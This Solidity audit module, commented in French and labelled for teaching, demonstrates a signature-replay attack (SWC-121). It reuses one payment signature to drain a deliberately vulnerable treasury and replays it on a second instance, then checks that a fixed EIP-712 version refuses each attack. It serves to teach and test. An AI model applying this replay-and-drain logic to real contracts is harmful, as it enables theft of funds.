// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Finding, ModuleAuditBase} from "./AuditModules.sol";
import {TresorerieVulnerable} from "../vulnerable/TresorerieVulnerable.sol";
import {TresorerieSecurisee} from "../fixed/TresorerieSecurisee.sol";

/// @title Module d'audit n°4 : rejeu de signature (SWC-121) - usage pedagogique uniquement
/// @notice Rejoue le scenario de test/04-rejeu-signature.test.js : rejeu sur le meme
///         contrat, rejeu sur une autre instance, signature expiree, mauvais signataire.
/// @dev CHOIX DE CONCEPTION. Un contrat ne possede pas de cle privee : il ne peut pas
///      produire de signature ECDSA. De plus, les tresoreries n'acceptent que les
///      signatures de leur proprietaire, fixe au deploiement.
///
///      Le script (scripts/audit-onchain.js) fait donc HORS CHAINE ce qu'un humain
///      ferait avec son portefeuille :
///        1. un compte de test deploie et finance les quatre tresoreries (il en est
///           le proprietaire) ;
///        2. il signe les autorisations de paiement, avec ce module comme
///           destinataire (le module joue le prestataire malhonnete) ;
///        3. un autre compte signe une autorisation (cas "mauvais signataire").
///      Le module recoit les adresses a sa creation et les signatures via
///      definirSignatures(), puis rejoue tout on-chain.
///
///      La version vulnerable ne contient aucune date limite : son "absence
///      d'expiration" est structurelle (aucun champ a verifier). Le temps ne
///      pouvant pas avancer dans une transaction, le module verifie seulement le
///      refus d'une signature expiree sur la version corrigee.
contract ModuleRejeuSignature is ModuleAuditBase {
    uint256 public constant MONTANT = 1 ether;

    /// @dev Signatures preparees hors chaine (voir definirSignatures).
    struct Signatures {
        bytes vulnerable;          // "payer 1 ETH au module", format TresorerieVulnerable
        bytes legitime;            // EIP-712, tresorerie corrigee A, nonce 0, echeance future
        uint256 echeanceLegitime;
        bytes expiree;             // EIP-712, tresorerie corrigee A, nonce 1, echeance passee
        uint256 echeanceExpiree;
        bytes autreSignataire;     // EIP-712, nonce 1, echeance future, mais signee par un autre compte
        uint256 echeanceAutre;
    }

    address public immutable preparateur; // compte qui a deploye le module et fournit les signatures
    TresorerieVulnerable public immutable vulnerableA;
    TresorerieVulnerable public immutable vulnerableB;
    TresorerieSecurisee public immutable corrigeeA;
    TresorerieSecurisee public immutable corrigeeB;

    Signatures private sigs;
    bool public signaturesDefinies;

    constructor(address vA, address vB, address cA, address cB) {
        preparateur = msg.sender;
        vulnerableA = TresorerieVulnerable(vA);
        vulnerableB = TresorerieVulnerable(vB);
        corrigeeA = TresorerieSecurisee(cA);
        corrigeeB = TresorerieSecurisee(cB);
    }

    /// @notice Enregistre les signatures preparees hors chaine (une seule fois).
    function definirSignatures(Signatures calldata s) external {
        require(msg.sender == preparateur, "Pas le preparateur");
        require(!signaturesDefinies, "Signatures deja definies");
        sigs = s;
        signaturesDefinies = true;
    }

    /// @dev Aucun ETH requis : les tresoreries sont deja financees par leur proprietaire.
    function fondsRequis() external pure returns (uint256) {
        return 0;
    }

    function run() external payable returns (Finding memory f) {
        require(signaturesDefinies, "Signatures non definies");

        f = Finding({
            id: 4,
            title: "Rejeu de signature (SWC-121)",
            severity: "Elevee",
            location: "contracts/vulnerable/TresorerieVulnerable.sol : executerPaiement()",
            rootCause: "La signature n'est pas memorisee et le message ne contient ni nonce, ni echeance, ni adresse du contrat, ni chainId.",
            fix: "Nonce par signataire, echeance et domaine EIP-712 (OpenZeppelin EIP712, ECDSA, Nonces - TresorerieSecurisee).",
            exploitSucceeded: _auditerVulnerable(),
            fixBlocksExploit: _auditerCorrige(),
            vulnerableAddr: address(vulnerableA),
            fixedAddr: address(corrigeeA)
        });

        _rendreFonds();
    }

    /// @dev Faille confirmee si la meme signature est acceptee plusieurs fois
    ///      (jusqu'a vider la tresorerie A) ET acceptee par la tresorerie B.
    function _auditerVulnerable() internal returns (bool) {
        address payable moi = payable(address(this));
        uint256 utilisations = 0;

        // Rejeu sur le meme contrat, tant qu'il reste de quoi payer.
        while (address(vulnerableA).balance >= MONTANT) {
            try vulnerableA.executerPaiement(moi, MONTANT, sigs.vulnerable) {
                utilisations++;
            } catch {
                break;
            }
        }
        bool rejeuMemeContrat = utilisations >= 2 && address(vulnerableA).balance == 0;

        // Rejeu sur une autre instance du meme proprietaire.
        bool rejeuAutreInstance;
        try vulnerableB.executerPaiement(moi, MONTANT, sigs.vulnerable) {
            rejeuAutreInstance = true;
        } catch {
            rejeuAutreInstance = false;
        }

        return rejeuMemeContrat && rejeuAutreInstance;
    }

    /// @dev Correction validee si le paiement legitime passe une fois, puis si le
    ///      rejeu, l'autre instance, la signature expiree et le mauvais signataire
    ///      sont tous refuses avec le message attendu.
    function _auditerCorrige() internal returns (bool) {
        address payable moi = payable(address(this));
        uint256 soldeA = address(corrigeeA).balance;
        uint256 soldeB = address(corrigeeB).balance;

        // Usage legitime (nonce 0).
        try corrigeeA.executerPaiement(moi, MONTANT, sigs.echeanceLegitime, sigs.legitime) {} catch {
            return false;
        }

        bool rejeu = _refuse(corrigeeA, sigs.echeanceLegitime, sigs.legitime, "Signature invalide");
        bool autreInstance = _refuse(corrigeeB, sigs.echeanceLegitime, sigs.legitime, "Signature invalide");
        bool expiree = _refuse(corrigeeA, sigs.echeanceExpiree, sigs.expiree, "Signature expiree");
        bool autreSignataire = _refuse(corrigeeA, sigs.echeanceAutre, sigs.autreSignataire, "Signature invalide");

        return
            rejeu &&
            autreInstance &&
            expiree &&
            autreSignataire &&
            address(corrigeeA).balance == soldeA - MONTANT &&
            address(corrigeeB).balance == soldeB;
    }

    /// @dev Vrai si le paiement est rejete avec exactement le message `attendu`.
    function _refuse(
        TresorerieSecurisee tresorerie,
        uint256 echeance,
        bytes memory signature,
        string memory attendu
    ) internal returns (bool) {
        try tresorerie.executerPaiement(payable(address(this)), MONTANT, echeance, signature) {
            return false;
        } catch Error(string memory raison) {
            return _memeTexte(raison, attendu);
        } catch {
            return false;
        }
    }
}
